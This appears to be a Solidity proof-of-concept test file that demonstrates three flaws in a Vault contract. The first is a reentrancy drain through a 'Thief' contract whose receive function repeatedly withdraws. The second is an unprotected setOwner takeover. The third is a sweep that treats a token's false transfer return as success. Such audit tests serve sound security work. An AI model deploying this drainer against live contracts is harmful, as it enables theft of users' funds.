// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import { Vault } from "../src/Vault.sol";

interface Vm {
    function prank(address) external;
    function deal(address, uint256) external;
}

contract Thief {
    Vault internal vault;

    constructor(Vault target) {
        vault = target;
    }

    function run() external payable {
        vault.deposit{ value: msg.value }();
        vault.withdraw(msg.value);
    }

    receive() external payable {
        if (address(vault).balance >= msg.value) vault.withdraw(msg.value);
    }
}

contract FalseToken {
    uint256 public moved;

    function transfer(address, uint256) external pure returns (bool) {
        return false;
    }
}

contract VaultPoC {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    Vault internal vault = new Vault();

    function test_poc_reentrancy() public {
        vm.deal(address(1), 5 ether);
        vm.prank(address(1));
        vault.deposit{ value: 5 ether }();

        Thief thief = new Thief(vault);
        thief.run{ value: 1 ether }();
        require(address(thief).balance == 6 ether, "nothing stolen");
    }

    function test_poc_anyoneTakesOwnership() public {
        vm.prank(address(2));
        vault.setOwner(address(2));
        require(vault.owner() == address(2), "owner kept");
    }

    function test_poc_failedSweepLooksPaid() public {
        FalseToken token = new FalseToken();
        vault.sweep(address(token), 1);
        require(token.moved() == 0, "tokens moved");
    }
}
